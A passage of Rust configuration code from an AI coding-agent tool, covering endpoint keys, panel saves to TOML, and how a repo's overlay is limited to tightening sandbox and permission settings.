    /// answering turns ([`output`](Self::output) == "image"). Such an
    /// endpoint stays out of the chat chain and out of the scout and
    /// extraction routing; the `generate_image` tool is its only
    /// caller. Any other value (or absent) reads as a text model.
    pub fn is_image_output(&self) -> bool {
        self.output
            .as_deref()
            .is_some_and(|output| output.eq_ignore_ascii_case("image"))
    }

    /// [`tool_guidance`](Self::tool_guidance) parsed, standard when
    /// absent or unrecognized.
    pub fn tool_guidance_in_force(&self) -> gertie_core::ToolGuidance {
        self.tool_guidance
            .as_deref()
            .and_then(gertie_core::ToolGuidance::parse)
            .unwrap_or_default()
    }

    /// Where the key comes from, for `gertie doctor`:
    /// ("env", "PPQ_API_KEY") means the named variable; None means
    /// nothing resolved.
    pub fn key_source(&self) -> Option<(&'static str, String)> {
        if let Some(name) = &self.api_key_env
            && std::env::var(name).is_ok_and(|value| !value.is_empty())
        {
            return Some(("env", name.clone()));
        }
        let conventional = format!("GERTIE_{}_API_KEY", self.env_name());
        if std::env::var(&conventional).is_ok_and(|value| !value.is_empty()) {
            return Some(("env", conventional));
        }
        if self.api_key.is_some() {
            return Some(("config", self.name.clone()));
        }
        None
    }

    /// The env-var-friendly endpoint name: `my-endpoint` → `MY_ENDPOINT`.
    pub(crate) fn env_name(&self) -> String {
        self.name.to_uppercase().replace([' ', '-'], "_")
    }
}

/// What the settings panel writes back: the full endpoint list, the
/// default, the sandbox flag, the MCP server list, and the agent
/// types. Deliberately whole-section replacement rather than a
/// key-by-key diff, the panel owns these five sections; every other
/// key, table, and comment in the file is untouchable.
#[derive(Debug, Default)]
pub struct ConfigEdits {
    pub endpoints: Vec<EndpointConfig>,
    pub default_endpoint: Option<String>,
    pub sandbox_bash: bool,
    pub memory_enabled: bool,
    pub memory_dream_days: u64,
    pub mcp_servers: Vec<McpServerConfig>,
    pub agents: Vec<AgentConfig>,
    /// The turn's budgets (None = leave the file's keys alone, 0 =
    /// remove the key, so the default reads through).
    pub max_tool_rounds: Option<usize>,
    pub grace_rounds: Option<usize>,
    pub max_turn_tokens: Option<u64>,
    /// New sessions' permission mode (None = leave the file's key
    /// alone; the panel always shows a choice, so its None means the
    /// user cleared a file-set value back to the default).
    pub default_mode: Option<Option<gertie_core::PermissionMode>>,
    /// Auto-settle's idle threshold in days (None = leave the file's
    /// key alone; Some(None) = the user turned it off).
    pub auto_settle_days: Option<Option<u64>>,
    /// The workspace check: None = leave the file's [verify] table
    /// alone; Some(None) = remove the command override; Some(Some(cmd))
    /// = write it.
    pub verify_command: Option<Option<String>>,
    pub verify_enabled: Option<bool>,
    /// The repo map: None = leave the file's [repo_map] alone.
    pub repo_map_enabled: Option<bool>,
    pub repo_map_budget: Option<Option<usize>>,
    /// Memory's frozen-index budget: None = leave the file's key alone.
    pub memory_index_budget: Option<Option<usize>>,
    /// Memory auto-apply tier: None = leave the file's key alone.
    pub memory_auto_apply: Option<String>,
    /// Web search: the panel always owns the choice ("none" = off =
    /// the [search] table is removed). The inactive transport's key is
    /// left as the file has it, so switching backends doesn't lose it.
    pub search_backend: String,
    /// SearXNG's instance URL, touched only when the backend is
    /// searxng (None = remove the key, the default reads through).
    pub search_base_url: Option<String>,
    /// Brave's key env var, touched only when the backend is brave.
    pub search_api_key_env: Option<String>,
    /// The Design page's changes, when it made any.
    pub design: DesignEdits,
    pub worktree: WorktreeEdits,
    pub remote: RemoteEdits,
}

impl ConfigEdits {
    /// Comments above a section header are the user's voice about the
    /// section, when the section is rebuilt wholesale, carry that
    /// prefix decor onto the first new table.
    fn carry_header_comment(root: &toml_edit::Table, key: &str, first: &mut toml_edit::Table) {
        let comment = root
            .get(key)
            .and_then(|item| item.as_array_of_tables())
            .and_then(|array| array.iter().next())
            .and_then(|table| table.decor().prefix().cloned());
        if let Some(comment) = comment {
            first.decor_mut().set_prefix(comment);
        }
    }

    fn apply_to_document(&self, doc: &mut toml_edit::DocumentMut) {
        let root = doc.as_table_mut();

        // Endpoints: the `[[endpoints]]` array is rebuilt wholesale.
        let mut endpoints = toml_edit::ArrayOfTables::new();
        for endpoint in &self.endpoints {
            let mut table = toml_edit::Table::new();
            table.insert("name", toml_edit::value(endpoint.name.clone()));
            table.insert("base_url", toml_edit::value(endpoint.base_url.clone()));
            table.insert("model", toml_edit::value(endpoint.model.clone()));
            if let Some(wire) = &endpoint.wire {
                table.insert("wire", toml_edit::value(wire.clone()));
            }
            if let Some(api_key_env) = &endpoint.api_key_env {
                table.insert("api_key_env", toml_edit::value(api_key_env.clone()));
            }
            if let Some(api_key) = &endpoint.api_key {
                table.insert("api_key", toml_edit::value(api_key.clone()));
            }
            if let Some(window) = endpoint.context_window {
                table.insert("context_window", toml_edit::value(window as i64));
            }
            // The keys the form doesn't show still round-trip: a save
            // from the panel must never drop a hand-written setting.
            if let Some(effort) = &endpoint.reasoning_effort {
                table.insert("reasoning_effort", toml_edit::value(effort.clone()));
            }
            if let Some(writes) = endpoint.memory_writes {
                table.insert("memory_writes", toml_edit::value(writes));
            }
            if let Some(guidance) = &endpoint.tool_guidance {
                table.insert("tool_guidance", toml_edit::value(guidance.clone()));
            }
            if let Some(vision) = endpoint.vision {
                table.insert("vision", toml_edit::value(vision));
            }
            if let Some(state) = endpoint.workspace_state {
                table.insert("workspace_state", toml_edit::value(state));
            }
            if let Some(secs) = endpoint.stall_timeout_secs {
                table.insert("stall_timeout_secs", toml_edit::value(secs as i64));
            }
            if let Some(output) = &endpoint.output {
                table.insert("output", toml_edit::value(output.clone()));
            }
            if let Some(fallback) = endpoint.fallback {
                table.insert("fallback", toml_edit::value(fallback));
            }
            endpoints.push(table);
        }
        if let Some(first) = endpoints.iter_mut().next() {
            Self::carry_header_comment(root, "endpoints", first);
        }
        root.insert("endpoints", toml_edit::Item::ArrayOfTables(endpoints));

        // The default: a name points at an endpoint; nothing means
        // "first one wins", so the key is removed rather than written.
        match &self.default_endpoint {
            Some(name) => {
                root.insert("default_endpoint", toml_edit::value(name.clone()));
            }
            None => {
                root.remove("default_endpoint");
            }
        }

        // Memory posture: the panel owns two keys of the [memory]
        // table (the switch and the cadence). The table is mutated in
        // place, so hand-written keys (index_budget, extract_endpoint)
        // survive a panel save untouched.
        if !matches!(root.get("memory"), Some(toml_edit::Item::Table(_))) {
            root.insert("memory", toml_edit::Item::Table(toml_edit::Table::new()));
        }
        let Some(toml_edit::Item::Table(memory)) = root.get_mut("memory") else {
            unreachable!("just inserted as a table")
        };
        memory.insert("enabled", toml_edit::value(self.memory_enabled));
        if let Some(tier) = &self.memory_auto_apply {
            memory.insert("auto_apply", toml_edit::value(tier.clone()));
        }
        if self.memory_dream_days > 0 {
            memory.insert(
                "dream_days",
                toml_edit::value(self.memory_dream_days as i64),
            );
        } else {
            // Zero means never: remove the key so the cadence is off
            // regardless of the getter's absent-key default (also 7,
            // DESIGN.md "Defaults"). The removal is the panel's
            // faithful record of a user-written 0.
            memory.remove("dream_days");
        }

        // Turn budgets: the panel owns two keys of the [turn] table,
        // same mutate-in-place contract as [memory] (hand-written
        // keys survive; None = the panel doesn't own the key, the
        // file's value and the built-in default read through).
        if !matches!(root.get("turn"), Some(toml_edit::Item::Table(_))) {
            root.insert("turn", toml_edit::Item::Table(toml_edit::Table::new()));
        }
        let Some(toml_edit::Item::Table(turn)) = root.get_mut("turn") else {
            unreachable!("just inserted as a table")
        };
        for (key, edit) in [
            ("max_tool_rounds", self.max_tool_rounds.map(|n| n as i64)),
            ("grace_rounds", self.grace_rounds.map(|n| n as i64)),
            ("max_tokens", self.max_turn_tokens.map(|n| n as i64)),
        ] {
            match edit {
                Some(0) => {
                    turn.remove(key);
                }
                Some(value) => {
                    turn.insert(key, toml_edit::value(value));
                }
                None => {}
            }
        }

        // New sessions' permission mode: a written key names the mode,
        // a cleared choice removes the key (the built-in default,
        // supervised, reads through). The [permissions] table is
        // mutated in place; hand-written keys survive.
        if let Some(mode) = &self.default_mode {
            if !matches!(root.get("permissions"), Some(toml_edit::Item::Table(_))) {
                root.insert(
                    "permissions",
                    toml_edit::Item::Table(toml_edit::Table::new()),
                );
            }
            let Some(toml_edit::Item::Table(permissions)) = root.get_mut("permissions") else {
                unreachable!("just inserted as a table")
            };
            match mode {
                Some(mode) => permissions.insert("default_mode", toml_edit::value(mode.as_str())),
                None => permissions.remove("default_mode"),
            };
        }

        // Auto-settle: Some(days) writes the threshold, Some(None)
        // removes the key (off), None leaves the file alone.
        if let Some(days) = &self.auto_settle_days {
            match days {
                Some(days) => {
                    root.insert("auto_settle_days", toml_edit::value(*days as i64));
                }
                None => {
                    root.remove("auto_settle_days");
                }
            }
        }

        // The workspace check: the [verify] table is mutated in place
        // (per-workspace keys survive); an off switch writes enabled =
        // false, an on one removes it (the default reads through).
        if self.verify_enabled.is_some() || self.verify_command.is_some() {
            if !matches!(root.get("verify"), Some(toml_edit::Item::Table(_))) {
                root.insert("verify", toml_edit::Item::Table(toml_edit::Table::new()));
            }
            let Some(toml_edit::Item::Table(verify)) = root.get_mut("verify") else {
                unreachable!("just inserted as a table")
            };
            match self.verify_enabled {
                Some(true) => {
                    verify.remove("enabled");
                }
                Some(false) => {
                    verify.insert("enabled", toml_edit::value(false));
                }
                None => {}
            }
            match &self.verify_command {
                Some(Some(command)) => {
                    verify.insert("command", toml_edit::value(command.clone()));
                }
                Some(None) => {
                    verify.remove("command");
                }
                None => {}
            }
        }

        // The repo map: same mutate-in-place contract; the budget's
        // cleared state removes the key so the default reads through.
        if self.repo_map_enabled.is_some() || self.repo_map_budget.is_some() {
            if !matches!(root.get("repo_map"), Some(toml_edit::Item::Table(_))) {
                root.insert("repo_map", toml_edit::Item::Table(toml_edit::Table::new()));
            }
            let Some(toml_edit::Item::Table(repo_map)) = root.get_mut("repo_map") else {
                unreachable!("just inserted as a table")
            };
            match self.repo_map_enabled {
                Some(true) => {
                    repo_map.remove("enabled");
                }
                Some(false) => {
                    repo_map.insert("enabled", toml_edit::value(false));
                }
                None => {}
            }
            match &self.repo_map_budget {
                Some(Some(budget)) => {
                    repo_map.insert("budget_tokens", toml_edit::value(*budget as i64));
                }
                Some(None) => {
                    repo_map.remove("budget_tokens");
                }
                None => {}
            }
        }

        // Memory's index budget rides the [memory] table, which the
        // panel already ensured exists above.
        if let Some(budget) = &self.memory_index_budget {
            if !matches!(root.get("memory"), Some(toml_edit::Item::Table(_))) {
                root.insert("memory", toml_edit::Item::Table(toml_edit::Table::new()));
            }
            let Some(toml_edit::Item::Table(memory)) = root.get_mut("memory") else {
                unreachable!("just inserted as a table")
            };
            match budget {
                Some(budget) => memory.insert("index_budget", toml_edit::value(*budget as i64)),
                None => memory.remove("index_budget"),
            };
        }

        // Security posture: the flag lives under [security]; a
        // non-table `security` key is pathological, replaced outright.
        if !matches!(root.get("security"), Some(toml_edit::Item::Table(_))) {
            root.insert("security", toml_edit::Item::Table(toml_edit::Table::new()));
        }
        let Some(toml_edit::Item::Table(security)) = root.get_mut("security") else {
            unreachable!("just normalized security to a table");
        };
        security.insert("sandbox_bash", toml_edit::value(self.sandbox_bash));

        // Web search: the panel owns the whole [search] table ("none"
        // removes it, the backend reads as off). The inactive
        // transport's key is untouched, so flipping back and forth
        // doesn't lose the other side's configuration.
        match self.search_backend.as_str() {
            "none" => {
                root.remove("search");
            }
            backend => {
                if !matches!(root.get("search"), Some(toml_edit::Item::Table(_))) {
                    root.insert("search", toml_edit::Item::Table(toml_edit::Table::new()));
                }
                let Some(toml_edit::Item::Table(search)) = root.get_mut("search") else {
                    unreachable!("just normalized search to a table");
                };
                search.insert("backend", toml_edit::value(backend.to_string()));
                if backend == "searxng" {
                    match &self.search_base_url {
                        Some(url) => search.insert("base_url", toml_edit::value(url.clone())),
                        None => search.remove("base_url"),
                    };
                }
                if backend == "brave" {
                    match &self.search_api_key_env {
                        Some(name) => search.insert("api_key_env", toml_edit::value(name.clone())),
                        None => search.remove("api_key_env"),
                    };
                }
            }
        }

        self.design.apply(root);
        self.worktree.apply(root);

        // MCP servers: same whole-array replacement as endpoints.
        let mut servers = toml_edit::ArrayOfTables::new();
        for server in &self.mcp_servers {
            let mut table = toml_edit::Table::new();
            table.insert("name", toml_edit::value(server.name.clone()));
            if let Some(url) = &server.url {
                table.insert("url", toml_edit::value(url.clone()));
            }
            if let Some(command) = &server.command {
                table.insert("command", toml_edit::value(command.clone()));
            }
            if !server.args.is_empty() {
                table.insert(
                    "args",
                    toml_edit::value(server.args.iter().cloned().collect::<toml_edit::Array>()),
                );
            }
            if let Some(secs) = server.timeout_secs {
                table.insert("timeout_secs", toml_edit::value(secs as i64));
            }
            if !server.env.is_empty() {
                let mut env = toml_edit::Table::new();
                for (key, value) in &server.env {
                    env.insert(key, toml_edit::value(value.clone()));
                }
                table.insert("env", toml_edit::Item::Table(env));
            }
            servers.push(table);
        }
        if let Some(first) = servers.iter_mut().next() {
            Self::carry_header_comment(root, "mcp_servers", first);
        }
        root.insert("mcp_servers", toml_edit::Item::ArrayOfTables(servers));

        // Agents: same whole-array replacement. Every field the panel
        // knows about is written back, a hand-written `invocation`
        // survives because the draft carries it, not because toml_edit
        // round-trips the table.
        let mut agents = toml_edit::ArrayOfTables::new();
        for agent in &self.agents {
            let mut table = toml_edit::Table::new();
            table.insert("name", toml_edit::value(agent.name.clone()));
            table.insert("description", toml_edit::value(agent.description.clone()));
            if agent.invocation == Invocation::User {
                table.insert("invocation", toml_edit::value("user".to_string()));
            }
            if let Some(model) = &agent.model {
                table.insert("model", toml_edit::value(model.clone()));
            }
            if let Some(endpoint) = &agent.endpoint {
                table.insert("endpoint", toml_edit::value(endpoint.clone()));
            }
            if let Some(prompt) = &agent.prompt {
                table.insert("prompt", toml_edit::value(prompt.clone()));
            }
            if let Some(tools) = &agent.tools {
                table.insert(
                    "tools",
                    toml_edit::value(tools.iter().cloned().collect::<toml_edit::Array>()),
                );
            }
            agents.push(table);
        }
        if let Some(first) = agents.iter_mut().next() {
            Self::carry_header_comment(root, "agents", first);
        }
        root.insert("agents", toml_edit::Item::ArrayOfTables(agents));
        self.remote.apply(root);
    }

    /// Writes these edits to `path`, preserving every comment,
    /// non-replaced key, and unknown section (toml_edit keeps the
    /// document's decor; only the four owned sections are rewritten).
    /// An unparseable existing file is an error, never a clobber.
    pub fn save(&self, path: &std::path::Path) -> Result<(), String> {
        let raw = std::fs::read_to_string(path).unwrap_or_default();
        let mut doc: toml_edit::DocumentMut = raw.parse().map_err(|error| {
            format!(
                "{} does not parse, so it can't be edited from the panel, fix it by hand: {error}",
                path.display()
            )
        })?;
        self.apply_to_document(&mut doc);
        if let Some(parent) = path.parent()
            && let Err(error) = std::fs::create_dir_all(parent)
        {
            return Err(format!("could not create {}: {error}", parent.display()));
        }
        write_private(path, &doc.to_string())
    }
}

impl Config {
    /// The scout endpoint `[routing]` names (#43), when it names one
    /// that is configured.
    pub fn scout_endpoint(&self) -> Option<&EndpointConfig> {
        let name = self.routing.as_ref()?.scout_endpoint.as_deref()?;
        self.endpoints
            .iter()
            .find(|endpoint| endpoint.name == name && !endpoint.is_image_output())
    }

    /// A warning when `[routing] scout_endpoint` names no usable
    /// endpoint: either it is not configured, or it is an image model
    /// that cannot read or search.
    pub fn scout_warning(&self) -> Option<String> {
        let name = self.routing.as_ref()?.scout_endpoint.as_deref()?;
        if self.scout_endpoint().is_some() {
            return None;
        }
        let named = self.endpoints.iter().find(|endpoint| endpoint.name == name);
        Some(match named {
            Some(_) => format!(
                "routing: scout_endpoint {name:?} is an image model, it cannot read or search, \
                 the leader does its work"
            ),
            None => format!(
                "routing: scout_endpoint {name:?} is not configured, the leader does its work"
            ),
        })
    }
}

impl Config {
    pub fn path() -> Option<PathBuf> {
        directories::ProjectDirs::from("dev", "gertie", "gertie")
            .map(|dirs| dirs.config_dir().join("config.toml"))
    }

    pub fn data_dir() -> Option<PathBuf> {
        directories::ProjectDirs::from("dev", "gertie", "gertie")
            .map(|dirs| dirs.data_dir().to_owned())
    }

    /// Loads the user config. A missing file is an empty config; a file
    /// that fails to parse is a *reported* error, never a silent fallback,
    /// the caller shows it in the UI.
    /// The environment names this config holds keys in (#147): every
    /// endpoint's and the search backend's `api_key_env`.
    pub fn credential_env_names(&self) -> Vec<String> {
        let mut names: Vec<String> = self
            .endpoints
            .iter()
            .filter_map(|endpoint| endpoint.api_key_env.clone())
            .collect();
        names.extend(
            self.search
                .as_ref()
                .and_then(|search| search.api_key_env.clone()),
        );
        names
    }

    /// Tells the tools what to withhold from child processes (#147).
    pub fn register_credentials(&self) {
        gertie_tools::set_credential_env(
            self.credential_env_names(),
            self.security.keep_env.clone(),
        );
    }

    pub fn load() -> Result<Self, String> {
        match Self::path() {
            Some(path) => Self::load_from(&path),
            None => Ok(Self::default()),
        }
    }

    /// Loads from an explicit path (the `--config` override). Same
    /// contract as `load`: missing file is an error, parse failure is the
    /// returned error.
    pub fn load_from(path: &std::path::Path) -> Result<Self, String> {
        let raw = std::fs::read_to_string(path)
            .map_err(|error| format!("could not read {}: {error}", path.display()))?;
        toml::from_str(&raw).map_err(|error| format!("could not parse {}: {error}", path.display()))
    }

    /// Loads the repo's overlay: `<workspace>/.gertie/config.toml`.
    /// A missing file is no overlay and no error; an unreadable or
    /// unparseable one is a reported error (never fatal, never
    /// silent, the label and the doctor carry it).
    pub fn load_project_overlay(workspace_root: &Path) -> (Option<ProjectOverlay>, Option<String>) {
        let path = workspace_root.join(".gertie").join("config.toml");
        let raw = match std::fs::read_to_string(&path) {
            Ok(raw) => raw,
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => return (None, None),
            Err(error) => {
                return (
                    None,
                    Some(format!("could not read {}: {error}", path.display())),
                );
            }
        };
        match toml::from_str::<ProjectOverlay>(&raw) {
            Ok(overlay) => {
                // The overlay is the repo speaking, untrusted input.
                // Unknown keys do nothing silently; a typo that does
                // nothing and a key that stopped meaning something both
                // deserve a word. (The user's config accepts unknown
                // keys without complaint: forward compatibility is a
                // feature there, not here.)
                let unknown = Self::unknown_overlay_keys(
                    &toml::from_str::<toml::Value>(&raw)
                        .unwrap_or(toml::Value::Table(Default::default())),
                );
                let warning = match unknown.as_slice() {
                    [] => None,
                    [one] => Some(format!("unrecognized key {one:?}, ignored")),
                    many => Some(format!(
                        "unrecognized keys {}: ignored",
                        many.iter()
                            .map(|key| format!("{key:?}"))
                            .collect::<Vec<_>>()
                            .join(", ")
                    )),
                };
                let warning = match (warning, Self::overlay_refusals(workspace_root, &overlay)) {
                    (Some(first), Some(second)) => Some(format!("{first}; {second}")),
                    (first, second) => first.or(second),
                };
                (Some(overlay), warning)
            }
            Err(error) => (
                None,
                Some(format!("could not parse {}: {error}", path.display())),
            ),
        }
    }

    /// What the overlay asks for and doesn't get (#172, #175), in words
    /// that say how to grant it.
    fn overlay_refusals(root: &Path, overlay: &ProjectOverlay) -> Option<String> {
        let online = overlay.mockups.as_ref().and_then(|mockups| mockups.network) == Some(true);
        let dev_url = overlay
            .design
            .as_ref()
            .and_then(|design| design.dev_url.as_deref())
            .filter(|url| !gertie_tools::screenshot::is_loopback(url));
        let mut refusals = Vec::new();
        if online {
            refusals.push(format!(
                "this project asks to render mockups online; to allow it, add {:?} = true under \
                 [mockups.workspaces] in your own config",
                root.to_string_lossy()
            ));
        }
        if let Some(url) = dev_url {
            refusals.push(format!(
                "design.dev_url {url:?} isn't on this machine, ignored"
            ));
        }
        if overlay
            .worktree
            .as_ref()
            .is_some_and(|worktree| worktree.setup.is_some())
        {
            refusals.push(
                "this project names a worktree setup command, ignored; only you can set one, in \
                 Settings under New worktrees"
                    .to_string(),
            );
        }
        (!refusals.is_empty()).then(|| refusals.join("; "))
    }

    /// The overlay's known keys, for the unknown-key warning. Two
    /// levels: the top-level keys, and the keys of each known section.
    fn unknown_overlay_keys(value: &toml::Value) -> Vec<String> {
        let Some(table) = value.as_table() else {
            return Vec::new();
        };
        let mut unknown = Vec::new();
        for (key, item) in table {
            match key.as_str() {
                "security" => unknown.extend(Self::unknown_section_keys(
                    item,
                    &["sandbox_bash", "sandbox_network"],
                )),
                "design" => {
                    unknown.extend(Self::unknown_section_keys(item, &["ui_files", "dev_url"]))
                }
                "mockups" => unknown.extend(Self::unknown_section_keys(item, &["network"])),
                "permissions" => {
                    unknown.extend(Self::unknown_section_keys(item, &["default_mode"]))
                }
                "worktree" => unknown.extend(Self::unknown_section_keys(
                    item,
                    &["branch_prefix", "copy", "link", "setup"],
                )),
                // auto_settle_days is the leaf that needs no section
                // check; everything else at top level is unrecognized.
                "auto_settle_days" => {}
                other => unknown.push(other.to_string()),
            }
        }
        unknown
    }

    fn unknown_section_keys(item: &toml::Value, known: &[&str]) -> Vec<String> {
        item.as_table()
            .map(|table| {
                table
                    .keys()
                    .filter(|key| !known.contains(&key.as_str()))
                    .cloned()
                    .collect()
            })
            .unwrap_or_default()
    }

    fn overlay_sandbox(overlay: Option<&ProjectOverlay>) -> Option<Resolved<bool>> {
        overlay
            .and_then(|overlay| overlay.security.as_ref())
            .and_then(|security| security.sandbox_bash.as_ref())
            .map(|inheritable| match inheritable {
                // Explicit Inherit: the next tier, the built-in
                // default, decides.
                Inheritable::Inherit => Resolved {
                    value: false,
                    origin: Origin::Default,
                },
                // The overlay may only tighten: on is the project's
                // posture, off stands down to the default (a cloned
                // repo never un-sandboxes).
                Inheritable::Set(true) => Resolved {
                    value: true,
                    origin: Origin::Project,
                },
                Inheritable::Set(false) => Resolved {
                    value: false,
                    origin: Origin::Default,
                },
            })
    }

    /// The bash sandbox in force: your config, else the repo's
    /// overlay, else off. The overlay may only turn it on: standing
    /// it down stands down to the built-in default, un-sandboxing is
    /// the user's alone.
    pub fn resolve_sandbox_bash(&self, overlay: Option<&ProjectOverlay>) -> Resolved<bool> {
        if let Some(value) = self.security.sandbox_bash {
            return Resolved {
                value,
                origin: Origin::User,
            };
        }
        Self::overlay_sandbox(overlay).unwrap_or(Resolved {
            value: false,
            origin: Origin::Default,
        })
    }

    /// The sandbox's network policy (#148): your config, else the
    /// repo overlay's (which may only close), else open.
    pub fn resolve_sandbox_network(
        &self,
        overlay: Option<&ProjectOverlay>,
    ) -> gertie_tools::sandbox::Network {
        use gertie_tools::sandbox::Network;
        let parse = |raw: &str| Network::parse(raw).unwrap_or(Network::All);
        if let Some(raw) = &self.security.sandbox_network {
            return parse(raw);
        }
        overlay
            .and_then(|overlay| overlay.security.as_ref())
            .and_then(|security| security.sandbox_network.as_deref())
            .map(parse)
            .unwrap_or_default()
    }

    /// Whether bash runs sandboxed: `sandbox_bash`, or any network
    /// policy (closing the network needs the sandbox to carry it).
    pub fn sandbox_on(&self, overlay: Option<&ProjectOverlay>) -> bool {
        self.resolve_sandbox_bash(overlay).value
            || self.resolve_sandbox_network(overlay) != gertie_tools::sandbox::Network::Open
    }

    /// The sandbox for bash in `root`, when one is on, with its
    /// network policy.
    pub fn sandbox_for(
        &self,
        root: &Path,
        overlay: Option<&ProjectOverlay>,
    ) -> Option<std::sync::Arc<gertie_tools::sandbox::Sandbox>> {
        self.sandbox_on(overlay).then(|| {
            // A worktree's linked folders are the main checkout's (#22):
            // a build there has to reach them.
            let linked = crate::worktree::main_checkout(root)
                .map(|main| crate::worktree::linked_folders(&main, root, &self.new_worktree(&main)))
                .unwrap_or_default();
            std::sync::Arc::new(
                gertie_tools::sandbox::Sandbox::new(root.to_path_buf())
                    .with_network(self.resolve_sandbox_network(overlay))
                    .with_linked(linked),
            )
        })
    }

    /// What a new worktree of `repo` starts with (#22): the repo's own
    /// lists and yours, and your command.
    pub fn new_worktree(&self, repo: &Path) -> WorktreeWorkspace {
        let mut start = self
            .worktree
            .as_ref()
            .and_then(|worktree| worktree.workspaces.get(workspace_key(repo).as_str()))
            .cloned()
            .unwrap_or_default();
        if let Some(asked) = Self::load_project_overlay(repo)
            .0
            .and_then(|overlay| overlay.worktree)
        {
            for (mine, theirs) in [(&mut start.copy, asked.copy), (&mut start.link, asked.link)] {
                for path in theirs {
                    if !mine.contains(&path) {
                        mine.push(path);
                    }
                }
            }
        }
        start.setup = start.setup.filter(|command| !command.trim().is_empty());
        start
    }

    /// The private-fetch gate: your config, else closed. Open is a
    /// posture only the user's config may name. A repo's dev server
    /// may be the whole point of the checkout, but the repo does not
    /// get to reopen LAN and metadata targets on its own: the overlay
    /// carries no such key, and it is never a model ask.
    pub fn resolve_allow_private_fetch(&self, overlay: Option<&ProjectOverlay>) -> Resolved<bool> {
        let _ = overlay;
        if let Some(value) = self.security.allow_private_fetch {
            return Resolved {
                value,
                origin: Origin::User,
            };
        }
        Resolved {
            value: false,
            origin: Origin::Default,
        }
    }

    /// The hottest starting posture a repo may name: accept_edits.
    /// This is a ceiling, not a tightening (it sits above the
    /// supervised default): what keeps it honest is what accept_edits
    /// means, checkpointed edits run unasked and reversible, and bash
    /// and MCP still prompt. Auto and full_access strip the prompt
    /// gate in ways only the user's own config should choose; a repo
    /// asking for them gets the clamp instead.
    fn clamp_project_mode(value: gertie_core::PermissionMode) -> gertie_core::PermissionMode {
        match value {
            gertie_core::PermissionMode::Auto | gertie_core::PermissionMode::FullAccess => {
                gertie_core::PermissionMode::AcceptEdits
            }
            calm => calm,
        }
    }

    /// The starting permission mode: your config, else the repo's
    /// overlay clamped to the accept_edits ceiling, else supervised.
    pub fn resolve_default_mode(
        &self,
        overlay: Option<&ProjectOverlay>,
    ) -> Resolved<gertie_core::PermissionMode> {
        if let Some(value) = self.permissions.default_mode {
            return Resolved {
                value,
                origin: Origin::User,
            };
        }
        overlay
            .and_then(|overlay| overlay.permissions.as_ref())
            .and_then(|permissions| permissions.default_mode.as_ref())
            .map(|inheritable| match inheritable {
                Inheritable::Inherit => Resolved {
                    value: gertie_core::PermissionMode::default(),
                    origin: Origin::Default,
                },
                Inheritable::Set(value) => Resolved {
                    value: Self::clamp_project_mode(*value),
                    origin: Origin::Project,
                },
            })
            .unwrap_or(Resolved {
                value: gertie_core::PermissionMode::default(),
                origin: Origin::Default,
            })
    }

    /// Long-term memory's switch: your config's say, else on (the
    /// amended default, DESIGN.md "Defaults": extraction on, dreaming
    /// on, the review inbox the only gate).
    pub fn memory_enabled(&self) -> bool {
        self.memory.as_ref().and_then(|m| m.enabled).unwrap_or(true)
    }

    pub fn memory_index_budget(&self) -> usize {
        self.memory
            .as_ref()
            .and_then(|m| m.index_budget)
            .unwrap_or(600)
    }

    /// Dreaming's cadence in days: your config's say, else 7 (the
    /// amended default, DESIGN.md "Defaults"; zero in the file still
    /// means never).
    /// The automatic-write tier (#124); an unknown value is the default.
    pub fn memory_auto_tier(&self) -> gertie_core::memory_turn::AutoTier {
        self.memory
            .as_ref()
            .and_then(|memory| memory.auto_apply.as_deref())
            .and_then(gertie_core::memory_turn::AutoTier::parse)
            .unwrap_or_default()
    }

    pub fn memory_dream_days(&self) -> u64 {
        self.memory.as_ref().and_then(|m| m.dream_days).unwrap_or(7)
    }

    /// The turn's tool-round budget: the user's value, else the loop's
    /// built-in default (the loop holds the constant; this resolves
    /// config's say).
    pub fn resolve_max_tool_rounds(&self) -> Option<usize> {
        self.turn
            .as_ref()
            .and_then(|t| t.max_tool_rounds)
            .filter(|rounds| *rounds > 0)
    }

    /// The most tokens one turn may use, None for no limit.
    pub fn resolve_max_turn_tokens(&self) -> Option<u64> {
        self.turn
            .as_ref()
            .and_then(|t| t.max_tokens)
            .filter(|tokens| *tokens > 0)
    }

    /// The grace window after the wrap-up nudge, same pattern.
    pub fn resolve_grace_rounds(&self) -> Option<usize> {
        self.turn
            .as_ref()
            .and_then(|t| t.grace_rounds)
            .filter(|rounds| *rounds > 0)
    }

    /// The compaction ceiling in tokens (None = the loop's default).
    pub fn resolve_compact_at(&self) -> Option<u64> {
        self.turn.as_ref().and_then(|t| t.compact_at_tokens)
    }

    pub fn resolve_auto_settle_days(
        &self,
        overlay: Option<&ProjectOverlay>,
    ) -> Resolved<Option<u64>> {
        if let Some(value) = self.auto_settle_days {
            return Resolved {
                value: Some(value),
                origin: Origin::User,
            };
        }
        match overlay.and_then(|overlay| overlay.auto_settle_days.as_ref()) {
            Some(Inheritable::Set(value)) => Resolved {
                value: Some(*value),
                origin: Origin::Project,
            },
            _ => Resolved {
                value: None,
                origin: Origin::Default,
            },
        }
    }

    /// The settle reclaim command in force.
    /// The settle reclaim command in force. The user's config only,
    /// the repo's overlay may not set a shell command (posture, not
    /// process), so the overlay parameter is accepted for chain
    /// symmetry and deliberately unread.
    pub fn resolve_settle_command(
        &self,
        _overlay: Option<&ProjectOverlay>,
    ) -> Resolved<Option<String>> {
        if let Some(value) = &self.settle_command {
            return Resolved {
                value: Some(value.clone()),
                origin: Origin::User,
            };
        }
        Resolved {
            value: None,
            origin: Origin::Default,
        }
    }

    /// The check for `workspace` (#40): off if `[verify] enabled =
    /// false`; else the workspace's entry in `[verify.commands]` (an
    /// empty one is off), else `[verify] command`, else inferred:
    /// `cargo check` for a Cargo workspace and `go build ./...` for a
    /// Go module, each only when the program is on PATH (a check that
    /// cannot run would send the model to fix nothing).
    pub fn resolve_verify(&self, workspace: &Path) -> Option<String> {
        self.resolve_verify_with(workspace, on_path)
    }

    /// [`resolve_verify`](Self::resolve_verify) with the PATH lookup
    /// named, so tests need not touch the process environment.
    fn resolve_verify_with(
        &self,
        workspace: &Path,
        on_path: impl Fn(&str) -> bool,
    ) -> Option<String> {
        let verify = self.verify.clone().unwrap_or_default();
        if verify.enabled == Some(false) {
            return None;
        }
        let key = workspace.to_string_lossy();
        if let Some(command) = verify.commands.get(key.trim_end_matches('/')) {
            return Some(command.trim().to_string()).filter(|command| !command.is_empty());
        }
        if let Some(command) = verify.command.filter(|command| !command.trim().is_empty()) {
            return Some(command);
        }
        let inferred = [
            ("Cargo.toml", "cargo", "cargo check --message-format=short"),
